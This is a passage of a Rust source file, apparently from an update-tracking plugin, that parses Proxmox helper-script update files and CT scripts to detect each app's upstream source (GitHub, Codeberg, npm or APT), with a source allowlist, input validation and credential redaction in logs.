#![expect(
    clippy::string_slice,
    clippy::indexing_slicing,
    reason = "string slices and array indices use byte positions derived from ASCII-only content or fixed-length pattern matching; UTF-8 boundary safety and index bounds are guaranteed by construction"
)]
use rootcause::prelude::*;
use std::borrow::Cow;
use uptrakit_plugin_infrastructure_core::PluginError;

/// Well-known path where PHS containers store their update script.
pub const UPDATE_SCRIPT_PATH: &str = "/usr/bin/update";

/// A known Proxmox-helper-scripts hosting repository.
#[derive(Debug, PartialEq, Eq)]
pub struct PhsSource {
    pub owner: &'static str,
    pub repo: &'static str,
    pub branch: &'static str,
    /// Path prefix inside the repo above `ct/` and `install/` ("" for repo root).
    pub scripts_root: &'static str,
}

/// All repositories the plugin recognises CT-script URLs from. Fixed allowlist
/// by design (spec D1): a general URL match would let a root-owned but
/// attacker-influenced update file point the plugin at arbitrary hosts.
///
/// `static`, not `const`: a `const` is inlined per use site with no guarantee
/// of a single address for the table; `static` guarantees exactly one.
pub static SOURCES: &[PhsSource] = &[
    PhsSource {
        owner: "community-scripts",
        repo: "ProxmoxVE",
        branch: "main",
        scripts_root: "",
    },
    PhsSource {
        owner: "community-scripts",
        repo: "ProxmoxVED",
        branch: "main",
        scripts_root: "",
    },
    PhsSource {
        owner: "tteck",
        repo: "Proxmox",
        branch: "main",
        scripts_root: "",
    },
    PhsSource {
        owner: "worried-networking",
        repo: "uptrakit",
        branch: "main",
        scripts_root: "scripts/pvehs",
    },
];

impl PhsSource {
    /// `""` for repo-root sources, `"{scripts_root}/"` otherwise — the `/`
    /// separator is emitted only when a root is present so URLs never carry a
    /// doubled slash.
    fn path_root(&self) -> String {
        if self.scripts_root.is_empty() {
            String::new()
        } else {
            format!("{}/", self.scripts_root)
        }
    }

    /// Canonical raw CT-script URL prefix (`raw.githubusercontent.com` form).
    pub fn ct_prefix(&self) -> String {
        format!(
            "https://raw.githubusercontent.com/{}/{}/{}/{}ct/",
            self.owner,
            self.repo,
            self.branch,
            self.path_root()
        )
    }

    /// Alternate CT-script URL prefix (`github.com/…/raw/…` form).
    pub fn ct_prefix_alt(&self) -> String {
        format!(
            "https://github.com/{}/{}/raw/{}/{}ct/",
            self.owner,
            self.repo,
            self.branch,
            self.path_root()
        )
    }

    /// The two canonical base forms a new-format entrypoint may carry in
    /// `COMMUNITY_SCRIPTS_URL`: the CT prefixes minus the trailing `ct/`
    /// segment and trailing slash. Derived from the prefix builders so the
    /// forms always include `scripts_root`; never hand-compose these from
    /// owner/repo/branch.
    fn base_forms(&self) -> [String; 2] {
        let strip = |prefix: String| {
            prefix
                .strip_suffix("ct/")
                .unwrap_or(&prefix)
                .trim_end_matches('/')
                .to_string()
        };
        [strip(self.ct_prefix()), strip(self.ct_prefix_alt())]
    }

    /// Canonical raw URL of the CT script for `slug`.
    pub fn ct_url(&self, slug: &str) -> String {
        format!("{}{slug}.sh", self.ct_prefix())
    }

    /// Canonical raw URL of the install script for `slug`.
    pub fn install_url(&self, slug: &str) -> String {
        format!(
            "https://raw.githubusercontent.com/{}/{}/{}/{}install/{slug}-install.sh",
            self.owner,
            self.repo,
            self.branch,
            self.path_root()
        )
    }
}

/// Common system-level APT packages that are never a PHS "main application".
///
/// Used by [`extract_apt_package_candidates`] to filter out infrastructure
/// dependencies when extracting candidate package names from install scripts.
pub const SYSTEM_APT_PACKAGES: &[&str] = &[
    "build-essential",
    "ca-certificates",
    "curl",
    "git",
    "gnupg",
    "gnupg2",
    "graphicsmagick",
    "imagemagick",
    "jq",
    "libssl-dev",
    "lsb-release",
    "nodejs",
    "npm",
    "openssl",
    "python3",
    "python3-dev",
    "python3-pip",
    "python3-setuptools",
    "software-properties-common",
    "sudo",
    "unzip",
    "wget",
    "zip",
    "apt-transport-https",
    "apt-utils",
];

/// npm package manager infrastructure packages that are never a PHS "main application".
///
/// Used by [`extract_npm_package`] to filter out tooling when extracting the
/// npm package name from install scripts.
pub const SYSTEM_NPM_PACKAGES: &[&str] = &["npm", "n", "nvm", "yarn", "pnpm", "corepack"];

/// Result of analysing a PHS CT script for upstream source type.
///
/// Exactly one upstream source type will be set for a successfully-classified
/// script:
/// - GitHub: `github_owner` + `github_repo`
/// - Codeberg: `codeberg_owner` + `codeberg_repo`
/// - npm: `npm_package`
/// - APT: `apt_package`
///
/// All fields being `None` means the script could not be classified.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct PhsScriptAnalysis {
    /// GitHub repository owner, if the app is GitHub-managed.
    pub github_owner: Option<String>,
    /// GitHub repository name, if the app is GitHub-managed.
    pub github_repo: Option<String>,
    /// Codeberg repository owner, detected via `check_for_codeberg_release` or `CODEBERG_REPO=`.
    pub codeberg_owner: Option<String>,
    /// Codeberg repository name, detected via `check_for_codeberg_release` or `CODEBERG_REPO=`.
    pub codeberg_repo: Option<String>,
    /// npm package name, if the app is npm-managed.
    pub npm_package: Option<String>,
    /// Debian package name, if the app is APT-managed.
    pub apt_package: Option<String>,
    /// Human-readable application name extracted from `APP=` assignment.
    pub app_name: Option<String>,
    /// Version file basename when it differs from the container slug.
    ///
    /// PHS stores the installed version in `/root/.<key>` where `<key>` is the
    /// first argument passed to `check_for_gh_release` or
    /// `check_for_codeberg_release`. When this key differs from the container
    /// slug (the `.sh` filename without extension), this field holds the key so
    /// the version helper script is invoked with the correct argument.
    ///
    /// Example: `paperless-ngx.sh` calls
    /// `check_for_gh_release "paperless" "paperless-ngx/paperless-ngx"`, so
    /// `version_file_basename = Some("paperless")` and the installed version
    /// lives in `/root/.paperless`, not `/root/.paperless-ngx`.
    ///
    /// When `None`, the container slug is used as the version file basename.
    pub version_file_basename: Option<String>,
}

impl PhsScriptAnalysis {
    /// Construct a GitHub-sourced analysis result.
    fn github(
        owner: String,
        repo: String,
        app_name: Option<String>,
        version_file_basename: Option<String>,
    ) -> Self {
        Self {
            github_owner: Some(owner),
            github_repo: Some(repo),
            app_name,
            version_file_basename,
            ..Self::default()
        }
    }

    /// Construct a Codeberg-sourced analysis result.
    fn codeberg(
        owner: String,
        repo: String,
        app_name: Option<String>,
        version_file_basename: Option<String>,
    ) -> Self {
        Self {
            codeberg_owner: Some(owner),
            codeberg_repo: Some(repo),
            app_name,
            version_file_basename,
            ..Self::default()
        }
    }

    /// Construct an npm-sourced analysis result.
    fn npm(package: String, app_name: Option<String>) -> Self {
        Self {
            npm_package: Some(package),
            app_name,
            ..Self::default()
        }
    }

    /// Construct an APT-sourced analysis result.
    fn apt(package: Option<String>, app_name: Option<String>) -> Self {
        Self {
            apt_package: package,
            app_name,
            ..Self::default()
        }
    }
}

/// A discovered PHS script reference extracted from the update script.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PhsScript {
    /// The slug extracted from the script URL (e.g. `booklore`, `crafty-controller`).
    pub slug: String,
    /// Canonical raw URL of the CT script at its matched source.
    pub script_url: String,
    /// Source repository the CT-script URL matched.
    pub source: &'static PhsSource,
}

// ── Script analysis ───────────────────────────────────────────────────────────

/// Join shell line continuations: a `\` at end of line is removed along with
/// the line break, exactly like the shell does. No separator is inserted —
/// the shell inserts none either; any space in the joined line comes from the
/// source text before the backslash.
///
/// Fed only to the release-call collectors so multi-line
/// `fetch_and_deploy_gh_release \` invocations parse; every other extractor
/// keeps the original line structure (spec D7). Runs of spaces in the joined
/// line are fine — `extract_quoted_arg` trims before each argument. Accepted
/// simplification: a line ending in `\\` (escaped backslash, a *literal*
/// backslash in shell) is also treated as a continuation — harmless for the
/// two collectors this feeds.
fn join_continuations(content: &str) -> String {
    let mut joined = String::with_capacity(content.len());
    for line in content.lines() {
        if let Some(stripped) = line.strip_suffix('\\') {
            joined.push_str(stripped);
        } else {
            joined.push_str(line);
            joined.push('\n');
        }
    }
    joined
}

/// First whitespace-delimited token containing `"://"` — used to surface an
/// unmatched URL when parsing finds no known source.
fn first_url_like_token(content: &str) -> Option<&str> {
    content
        .split_whitespace()
        .find(|token| token.contains("://"))
}

/// Redact a URL's `userinfo@` component before it is logged.
///
/// The "No secrets in logs" invariant (AGENTS.md) applies to any URL surfaced
/// via `tracing`, including the unmatched-source WARN in [`parse_phs_scripts`]:
/// an untrusted `/usr/bin/update` file can embed a credential directly in a
/// URL (`https://user:token@host/...`), and that credential must never reach
/// the log verbatim. Everything between `"://"` and the **last** `@` inside the
/// authority is replaced with a fixed `***` marker. The authority ends at the
/// first following `/`, `?`, or `#`, so an `@` appearing later, in the path, is
/// not userinfo and is left untouched; taking the last `@` rather than the
/// first matters because the userinfo may itself contain a raw `@`
/// (`https://user:p@ss@host/...`), where splitting on the first one would leak
/// the tail of the password. URLs with no userinfo (or no `"://"` at all) are
/// returned unchanged, borrowed rather than allocated.
fn redact_url_userinfo_for_logging(url: &str) -> Cow<'_, str> {
    let Some((scheme, rest)) = url.split_once("://") else {
        return Cow::Borrowed(url);
    };
    let authority_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let Some(at) = rest[..authority_end].rfind('@') else {
        return Cow::Borrowed(url);
    };
    Cow::Owned(format!("{scheme}://***@{}", &rest[at + 1..]))
}

/// Analyse the content of a PHS CT script to determine the upstream source type.
///
/// Detection priority:
/// 1. `check_for_gh_release` / `fetch_and_deploy_gh_release` calls, preferring the
///    call whose first key argument **slug-matches** `slug` (case-insensitive, with
///    optional hyphen normalisation).
/// 2. Bare `GH_REPO="owner/repo"` or `GH_REPO='owner/repo'` variable assignment.
/// 3. `check_for_codeberg_release` / `fetch_and_deploy_codeberg_release` calls,
///    same best-match/fallback logic as GitHub P1.
/// 4. Bare `CODEBERG_REPO="owner/repo"` or `CODEBERG_REPO='owner/repo'` assignment.
/// 5. npm global install (`npm install -g <pkg>` / `npm i -g <pkg>` /
///    `npm install --global <pkg>`) with a non-system package name.
/// 6. APT `install` with a non-system package name (only when no other upstream
///    was detected).
///
/// `app_name` is always extracted from the first `APP="…"` or `APP='…'` line.
pub fn analyze_phs_script(slug: &str, content: &str) -> PhsScriptAnalysis {
    let app_name = extract_app_name(content);

    // Release calls may be split across `\`-continued lines (the Uptrakit CT
    // script does this); join once and feed only the two collectors.
    let joined = join_continuations(content);

    // ── GitHub detection ──────────────────────────────────────────────────────
    // Collect all (key, owner, repo) triples from priority-1 patterns.
    let p1_matches = collect_gh_release_calls(&joined);

    if !p1_matches.is_empty() {
        // Prefer the first call whose key slug-matches the container slug.
        let best = p1_matches
            .iter()
            .find(|(key, _, _)| slug_matches(key, slug))
            .or_else(|| p1_matches.first());

        if let Some((best_key, owner, repo)) = best
            && is_valid_gh_component(owner)
            && is_valid_gh_component(repo)
        {
            return PhsScriptAnalysis::github(
                owner.clone(),
                repo.clone(),
                app_name,
                derive_version_file_basename(best_key, slug),
            );
        }
    }

    // Priority 2: bare GH_REPO= assignment.
    if let Some((owner, repo)) = extract_gh_repo_var(content)
        && is_valid_gh_component(&owner)
        && is_valid_gh_component(&repo)
    {
        return PhsScriptAnalysis::github(owner, repo, app_name, None);
    }

    // ── Codeberg detection ────────────────────────────────────────────────────
    // Priority 3: check_for_codeberg_release / fetch_and_deploy_codeberg_release.
    let cb_matches = collect_codeberg_release_calls(&joined);

    if !cb_matches.is_empty() {
        let best = cb_matches
            .iter()
            .find(|(key, _, _)| slug_matches(key, slug))
            .or_else(|| cb_matches.first());

        if let Some((best_key, owner, repo)) = best
            && is_valid_gh_component(owner)
            && is_valid_gh_component(repo)
        {
            return PhsScriptAnalysis::codeberg(
                owner.clone(),
                repo.clone(),
                app_name,
                derive_version_file_basename(best_key, slug),
            );
        }
    }

    // Priority 4: bare CODEBERG_REPO= assignment.
    if let Some((owner, repo)) = extract_codeberg_repo_var(content)
        && is_valid_gh_component(&owner)
        && is_valid_gh_component(&repo)
    {
        return PhsScriptAnalysis::codeberg(owner, repo, app_name, None);
    }

    // ── npm detection (priority over APT) ─────────────────────────────────────
    if let Some(npm_pkg) = extract_npm_package(content) {
        return PhsScriptAnalysis::npm(npm_pkg, app_name);
    }

    // ── APT detection (only when no GitHub, Codeberg, or npm upstream found) ──
    PhsScriptAnalysis::apt(extract_apt_package(content), app_name)
}

/// Extract APT package candidates from an install script.
///
/// Used as the install-script fallback when the CT script only has `apt upgrade -y`
/// and no specific `apt install <package>` line.  Returns all non-system packages
/// mentioned in `apt install` lines, deduplicated in first-seen order.
pub fn extract_apt_package_candidates(content: &str) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    let mut candidates = Vec::new();

    for pkg in apt_install_packages(content) {
        if SYSTEM_APT_PACKAGES.contains(&pkg.as_str()) {
            continue;
        }
        if !is_valid_deb_package(&pkg) {
            continue;
        }
        if seen.insert(pkg.clone()) {
            candidates.push(pkg);
        }
    }

    candidates
}

/// Parse a single shell line for an `npm install -g <pkg>` pattern.
///
/// Detects:
/// - `npm install -g <pkg>`
/// - `npm install --global <pkg>`
/// - `npm i -g <pkg>`
///
/// Strips a `@version` suffix from the package name (handles `n8n@latest`,
/// `n8n@${VAR}`, `n8n@1.2.3`, and `@scope/name@ver`).
///
/// Returns `None` if the line does not match.
pub fn parse_npm_install_global_line(line: &str) -> Option<String> {
    let line = line.trim();
    // Strip common shell variable prefixes ($STD, DEBIAN_FRONTEND=..., etc.)
    let line = strip_shell_prefixes(line);

    // Must start with `npm`.
    let after_npm = line.strip_prefix("npm")?;
    if !after_npm.is_empty() && !after_npm.starts_with([' ', '\t']) {
        return None;
    }

    // Walk through tokens looking for the subcommand and the `-g`/`--global` flag.
    let mut tokens = after_npm.split_whitespace().peekable();
    let mut found_global = false;
    let mut found_install = false;

    for tok in &mut tokens {
        if found_install && found_global {
            // This token should be the package name.
            if tok.starts_with('-') {
                // Another flag — keep looking.
                continue;
            }
            // Strip optional @version suffix.
            let pkg = strip_npm_version_suffix(tok);
            if !pkg.is_empty() {
                return Some(pkg.to_string());
            }
            return None;
        }

        match tok {
            "install" | "i" => found_install = true,
            "-g" | "--global" => found_global = true,
            _ if tok.starts_with('-') => {
                // Other flag — skip.
            }
            _ => {
                // Non-flag token before install — could be an env var value; skip.
            }
        }
    }

    None
}

/// Strip an `@version` suffix from an npm package name token.
///
/// Handles:
/// - `n8n@1.2.3` → `n8n`
/// - `n8n@latest` → `n8n`
/// - `n8n@${VAR}` → `n8n`
/// - `@scope/name@ver` → `@scope/name`
/// - `n8n` (no suffix) → `n8n`
fn strip_npm_version_suffix(token: &str) -> &str {
    if token.starts_with('@') {
        // Scoped package: find the second `@` (if any) after the `/`.
        if let Some(slash_pos) = token.find('/') {
            let after_slash = &token[slash_pos + 1..];
            if let Some(at_pos) = after_slash.find('@') {
                return &token[..slash_pos + 1 + at_pos];
            }
        }
        // No slash or no second `@` → return whole token.
        token
    } else {
        // Plain package: strip at the first `@`.
        match token.find('@') {
            Some(pos) => &token[..pos],
            None => token,
        }
    }
}

/// Validate an npm package identifier (plain or scoped) for use in PHS detection.
///
/// Mirrors the rules in `uptrakit-plugin-package-manager-npm::validate_identifier`
/// but is defined here to avoid a circular dependency between the PHS discovery
/// plugin and the npm plugin crate.
fn is_valid_npm_identifier(pkg: &str) -> bool {
    if pkg.is_empty() || pkg.len() > 214 {
        return false;
    }
    if let Some(without_at) = pkg.strip_prefix('@') {
        let Some(slash) = without_at.find('/') else {
            return false;
        };
        let scope = &without_at[..slash];
        let name = &without_at[slash + 1..];
        is_valid_npm_name_part(scope) && is_valid_npm_name_part(name)
    } else {
        is_valid_npm_name_part(pkg)
    }
}

/// Validate a single npm name component (scope or package name).
fn is_valid_npm_name_part(part: &str) -> bool {
    if part.is_empty() || part.len() > 214 {
        return false;
    }
    let first = match part.chars().next() {
        Some(c) => c,
        None => return false,
    };
    if !first.is_ascii_lowercase() && !first.is_ascii_digit() {
        return false;
    }
    if part.contains("..") {
        return false;
    }
    part.chars()
        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '.' | '_'))
}

/// Extract the npm package from the first matching `npm install -g <pkg>` line.
///
/// Iterates all lines, calls [`parse_npm_install_global_line`], filters out
/// system npm packages and validates with [`is_valid_npm_identifier`]. Returns
/// the first match.
pub fn extract_npm_package(content: &str) -> Option<String> {
    for line in content.lines() {
        let Some(pkg) = parse_npm_install_global_line(line) else {
            continue;
        };
        if SYSTEM_NPM_PACKAGES.contains(&pkg.as_str()) {
            continue;
        }
        if !is_valid_npm_identifier(&pkg) {
            continue;
        }
        return Some(pkg);
    }
    None
}

// ── Private helpers ───────────────────────────────────────────────────────────

/// Derive the version file basename from a `check_for_gh_release` key.
///
/// PHS writes the installed version to `/root/.<key>` where `<key>` is the
/// first argument to `check_for_gh_release`. When that key is a valid PHS slug
/// (`[a-z0-9][a-z0-9-]*`) and differs from the container slug, we return
/// `Some(key)` so callers can read the correct file.
///
/// Returns `None` when:
/// - The key equals the slug (no override needed).
/// - The key contains uppercase or other characters outside `[a-z0-9-]`
///   (we cannot safely map those to a predictable version file path).
fn derive_version_file_basename(key: &str, slug: &str) -> Option<String> {
    if is_valid_slug(key) && key != slug {
        Some(key.to_string())
    } else {
        None
    }
}

/// Extract all `apt install <pkg>` package names from `content`.
///
/// Handles both `apt install` and `apt-get install`, optional flags such as
/// `--only-upgrade`, `-y`, and `--no-install-recommends`.
fn apt_install_packages(content: &str) -> Vec<String> {
    let mut packages = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        // Match `apt install` or `apt-get install` with optional flags/options.
        // We look for the literal word "install" after "apt" or "apt-get",
        // then collect the first non-flag token.
        if let Some(pkg) = parse_apt_install_line(line) {
            packages.push(pkg);
        }
    }
    packages
}

/// Parse a single shell line for `apt[-get] [opts] install [opts] <pkg>`.
///
/// Returns the first non-flag argument after `install`, or `None` if the line
/// does not match.
fn parse_apt_install_line(line: &str) -> Option<String> {
    // Strip variable prefixes like `$STD `, `DEBIAN_FRONTEND=noninteractive `, etc.
    let stripped = strip_shell_prefixes(line);

    // Must start with apt or apt-get.
    let after_apt = stripped
        .strip_prefix("apt-get")
        .or_else(|| stripped.strip_prefix("apt"))?;

    // Must be a word boundary (space, end of string, or nothing else).
    if !after_apt.is_empty() && !after_apt.starts_with([' ', '\t']) {
        return None;
    }

    // Walk through tokens looking for "install".
    let mut tokens = after_apt.split_whitespace();
    let mut found_install = false;
    let mut pkg: Option<String> = None;

    for tok in &mut tokens {
        if found_install {
            if tok.starts_with('-') {
                // Flag — skip (handles `--option=value` forms too).
                continue;
            }
            // First non-flag token after install is the package name.
            pkg = Some(tok.to_string());
            break;
        } else if tok == "install" {
            found_install = true;
        }
        // Other tokens before install are flags/env vars — just skip.
    }

    pkg
}

/// Strip common shell variable/function prefixes from a line.
///
/// Handles patterns like `$STD `, `$SUDO `, `DEBIAN_FRONTEND=... `, etc.
fn strip_shell_prefixes(line: &str) -> &str {
    let mut s = line;
    loop {
        let prev = s;
        // Strip leading `$VARNAME` tokens (e.g. `$STD`, `$SUDO`).
        if let Some(rest) = s.strip_prefix('$') {
            let end = rest.find([' ', '\t']).map(|i| i + 1).unwrap_or(rest.len());
            s = rest[end..].trim_start();
        }
        // Strip `KEY=VALUE` env assignments.
        else if let Some(pos) = s.find('=') {
            let key = &s[..pos];
            if key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                let rest = s[pos + 1..].trim_start_matches(|c: char| c != ' ' && c != '\t');
                s = rest.trim_start();
            } else {
                break;
            }
        } else {
            break;
        }
        if s == prev {
            break;
        }
    }
    s
}

/// Collect all `(key, owner, repo)` triples from `check_for_gh_release` and
/// `fetch_and_deploy_gh_release` calls in `content`.
fn collect_gh_release_calls(content: &str) -> Vec<(String, String, String)> {
    let mut results = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        for prefix in &["check_for_gh_release", "fetch_and_deploy_gh_release"] {
            if let Some(rest) = line.find(prefix).map(|i| &line[i + prefix.len()..])
                && let Some((key, owner, repo)) = parse_gh_call_args(rest)
            {
                results.push((key, owner, repo));
            }
        }
    }
    results
}

/// Parse the argument list `"key" "owner/repo"` from the remainder of a
/// `check_for_gh_release` or `fetch_and_deploy_gh_release` call.
///
/// Returns `(key, owner, repo)` on success.
fn parse_gh_call_args(rest: &str) -> Option<(String, String, String)> {
    let rest = rest.trim();

    // First quoted argument: the key.
    let (key, after_key) = extract_quoted_arg(rest)?;

    // Second quoted argument: the repo in `owner/repo` form.
    let (repo_str, _) = extract_quoted_arg(after_key.trim())?;

    let slash = repo_str.find('/')?;
    let owner = repo_str[..slash].to_string();
    let repo = repo_str[slash + 1..].to_string();

    Some((key, owner, repo))
}

/// Extract the content of a single-quoted or double-quoted string from the
/// start of `s`.  Returns `(content, remainder_after_closing_quote)`.
fn extract_quoted_arg(s: &str) -> Option<(String, &str)> {
    let s = s.trim_start();
    let quote = s.chars().next()?;
    if quote != '"' && quote != '\'' {
        return None;
    }
    let rest = &s[1..];
    let close = rest.find(quote)?;
    Some((rest[..close].to_string(), &rest[close + 1..]))
}

/// Extract the `owner`/`repo` pair from a `GH_REPO="owner/repo"` or
/// `GH_REPO='owner/repo'` assignment.
fn extract_gh_repo_var(content: &str) -> Option<(String, String)> {
    for line in content.lines() {
        let line = line.trim();
        let rest = if let Some(r) = line.strip_prefix("GH_REPO=") {
            r
        } else {
            continue;
        };
        let (repo_str, _) = extract_quoted_arg(rest)?;
        let slash = repo_str.find('/')?;
        let owner = repo_str[..slash].to_string();
        let repo = repo_str[slash + 1..].to_string();
        return Some((owner, repo));
    }
    None
}

/// Collect all `(key, owner, repo)` triples from `check_for_codeberg_release`
/// and `fetch_and_deploy_codeberg_release` calls in `content`.
///
/// Mirrors [`collect_gh_release_calls`] but matches the Codeberg-named PHS
/// function prefixes used in community-scripts install scripts for Codeberg-hosted apps.
fn collect_codeberg_release_calls(content: &str) -> Vec<(String, String, String)> {
    let mut results = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        for prefix in &[
            "check_for_codeberg_release",
            "fetch_and_deploy_codeberg_release",
        ] {
            if let Some(rest) = line.find(prefix).map(|i| &line[i + prefix.len()..])
                && let Some((key, owner, repo)) = parse_gh_call_args(rest)
            {
                results.push((key, owner, repo));
            }
        }
    }
    results
}

/// Extract the `owner`/`repo` pair from a `CODEBERG_REPO="owner/repo"` or
/// `CODEBERG_REPO='owner/repo'` assignment.
///
/// Mirrors [`extract_gh_repo_var`] but looks for the `CODEBERG_REPO=` prefix.
fn extract_codeberg_repo_var(content: &str) -> Option<(String, String)> {
    for line in content.lines() {
        let line = line.trim();
        let rest = if let Some(r) = line.strip_prefix("CODEBERG_REPO=") {
            r
        } else {
            continue;
        };
        let (repo_str, _) = extract_quoted_arg(rest)?;
        let slash = repo_str.find('/')?;
        let owner = repo_str[..slash].to_string();
        let repo = repo_str[slash + 1..].to_string();
        return Some((owner, repo));
    }
    None
}

/// Extract the APT package name from the first `apt install <pkg>` line.
fn extract_apt_package(content: &str) -> Option<String> {
    apt_install_packages(content)
        .into_iter()
        .find(|pkg| is_valid_deb_package(pkg))
}

/// Extract the value of `APP="…"` or `APP='…'` from content.
fn extract_app_name(content: &str) -> Option<String> {
    for line in content.lines() {
        let line = line.trim();
        if let Some(rest) = line.strip_prefix("APP=")
            && let Some((name, _)) = extract_quoted_arg(rest)
            && !name.is_empty()
        {
            return Some(name);
        }
    }
    None
}

/// Check whether `key` slug-matches `slug` using three increasingly loose
/// comparison strategies.
fn slug_matches(key: &str, slug: &str) -> bool {
    // a. Exact case-insensitive match.
    if key.eq_ignore_ascii_case(slug) {
        return true;
    }
    // b. Strip hyphens from key, compare to slug.
    let key_no_hyphens = key.replace('-', "");
    if key_no_hyphens.eq_ignore_ascii_case(slug) {
        return true;
    }
    // c. Strip hyphens from slug, compare to key.
    let slug_no_hyphens = slug.replace('-', "");
    slug_no_hyphens.eq_ignore_ascii_case(key)
}

/// Validate a GitHub `owner` or `repo` component: must be non-empty and must
/// not contain `/` or `..` (path traversal guards).
fn is_valid_gh_component(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 100
        && !s.contains("..")
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '-')
}

/// Validate a Debian package name: `^[a-z0-9][a-z0-9+.-]+$`.
fn is_valid_deb_package(pkg: &str) -> bool {
    if pkg.len() < 2 {
        return false;
    }
    let mut chars = pkg.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    if !first.is_ascii_lowercase() && !first.is_ascii_digit() {
        return false;
    }
    chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '+' || c == '.' || c == '-')
}

/// Extract the literal value of `export {key}="value"` from shell content
/// without evaluating any shell. Only whole-line literal assignments match:
/// the line is trimmed, must start with `export {key}=`, one layer of
/// matching single or double quotes is stripped, and any value containing
/// shell metacharacters or whitespace is rejected. Returns the first
/// accepted value.
fn extract_export_literal(content: &str, key: &str) -> Option<String> {
    /// Characters that indicate the value is not a plain literal (command
    /// substitution, variable expansion, quoting tricks, globs, redirects).
    /// Rejecting them keeps this a pure text extraction, never an eval.
    const SHELL_METACHARACTERS: &[char] = &[
        '$', '`', '\\', '"', '\'', ';', '&', '|', '(', ')', '<', '>', '{', '}', '*', '?', '~', '#',
        '!', '=',
    ];
    let prefix = format!("export {key}=");
    for line in content.lines() {
        let trimmed = line.trim();
        let Some(raw) = trimmed.strip_prefix(prefix.as_str()) else {
            continue;
        };
        let value = if let Some(v) = raw.strip_prefix('"').and_then(|v| v.strip_suffix('"')) {
            v
        } else if let Some(v) = raw.strip_prefix('\'').and_then(|v| v.strip_suffix('\'')) {
            v
        } else {
            raw
        };
        if value.is_empty() {
            continue;
        }
        if value.contains(SHELL_METACHARACTERS) || value.chars().any(char::is_whitespace) {
            tracing::trace!(key, "rejecting non-literal export value");
            continue;
        }
        return Some(value.to_string());
    }
    None
}

/// Parse the new-format update entrypoint (community-scripts `core`
/// generator): the file carries no literal CT URL; it composes one from
/// `COMMUNITY_SCRIPTS_URL` and `UPDATE_SCRIPT_NAME` export lines. The base
/// must equal (exactly) one canonical base form of a known source; on a
/// match the emitted URL is rebuilt from the source table (`ct_url`), never
/// taken from file text. An unknown base yields no match: the source
/// allowlist is a security control.
fn parse_new_format_entrypoint(content: &str) -> Option<PhsScript> {
    let base = extract_export_literal(content, "COMMUNITY_SCRIPTS_URL")?;
    let slug = extract_export_literal(content, "UPDATE_SCRIPT_NAME")?;
    if !is_valid_slug(&slug) {
        tracing::trace!("rejecting new-format entrypoint with invalid slug");
        return None;
    }
    let base_trimmed = base.trim_end_matches('/');
    let source = SOURCES
        .iter()
        .find(|source| source.base_forms().iter().any(|form| form == base_trimmed))?;
    Some(PhsScript {
        script_url: source.ct_url(&slug),
        slug,
        source,
    })
}

/// Parse CT-script references out of the PHS `/usr/bin/update` file.
///
/// Scans every line for CT-script URLs from any [`SOURCES`] entry, in both the
/// raw (`raw.githubusercontent.com`) and `github.com/…/raw/…` forms.
/// Deduplicates by bare slug — first occurrence wins, regardless of source
/// (spec D4: bare-slug identity); within a single line, [`SOURCES`]
/// declaration order decides, not textual order. Returned `script_url`s are
/// normalised to the matched source's canonical raw form. When the literal
/// scan finds nothing, a second pass extracts literal `export` variables to
/// handle the new-format entrypoint that composes its URL at runtime.
pub fn parse_phs_scripts(content: &str) -> Vec<PhsScript> {
    let mut scripts = Vec::new();
    let mut seen = std::collections::HashSet::new();

    // Prefixes are loop-invariant: build them once per call (the old code
    // hoisted them as consts; formatted Strings can't be const, so hoist here).
    let prefixes: Vec<(String, &'static PhsSource)> = SOURCES
        .iter()
        .flat_map(|source| {
            [
                (source.ct_prefix(), source),
                (source.ct_prefix_alt(), source),
            ]
        })
        .collect();

    for line in content.lines() {
        for (prefix, source) in prefixes.iter().map(|(p, s)| (p.as_str(), *s)) {
            let mut search_from = 0;
            while let Some(prefix_start) = line[search_from..].find(prefix) {
                let slug_start = search_from + prefix_start + prefix.len();
                // Advance to just past the matched prefix (not past the ".sh")
                // before any validation, so a rejected candidate cannot swallow
                // a later URL on the same line.
                search_from = slug_start;
                let remaining = &line[slug_start..];
                let Some(sh_pos) = remaining.find(".sh") else {
                    continue;
                };
                let slug = &remaining[..sh_pos];
                if !is_valid_slug(slug) {
                    tracing::trace!(slug, "skipping invalid PHS slug");
                    continue;
                }
                if seen.insert(slug.to_string()) {
                    scripts.push(PhsScript {
                        slug: slug.to_string(),
                        script_url: source.ct_url(slug),
                        source,
                    });
                }
            }
        }
    }

    // New-format entrypoint (community-scripts `core` generator): no literal
    // CT URL appears in the file; it is composed from literal `export`
    // variables. Run the extraction pass only when the literal scanner found
    // nothing — both formats coexist across the fleet.
    if scripts.is_empty()
        && let Some(script) = parse_new_format_entrypoint(content)
    {
        scripts.push(script);
    }

    if scripts.is_empty() {
        // WARN only when there is an actionable URL to show. A /usr/bin/update
        // with no URLs at all is simply not PHS-managed — a recurring WARN
        // with no payload would be pure noise on such hosts.
        if let Some(first_url) = first_url_like_token(content) {
            let redacted_first_url = redact_url_userinfo_for_logging(first_url);
            tracing::warn!(
                first_url = %redacted_first_url,
                "no known PHS source matched any URL in the update file"
            );
        } else {
            tracing::debug!("update file contains no URLs; not a PHS-managed host");
        }
    } else {
        tracing::debug!(count = scripts.len(), "parsed PHS scripts from update file");
    }
    scripts
}

// ── Existing helper functions (unchanged) ─────────────────────────────────────

/// Convert a slug to a human-readable display name.
///
/// Splits on `-`, capitalizes the first letter of each word, and joins with spaces.
pub fn slug_to_display_name(slug: &str) -> String {
    slug.split('-')
        .map(|word| {
            let mut chars = word.chars();
            match chars.next() {
                Some(c) => {
                    let upper: String = c.to_uppercase().collect();
                    format!("{upper}{}", chars.as_str())
                }
                None => String::new(),
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// Parse a version string from the content of a PHS version file.
///
/// Returns `None` if the content is empty or whitespace-only.
pub fn parse_version_file(content: &str) -> Option<&str> {
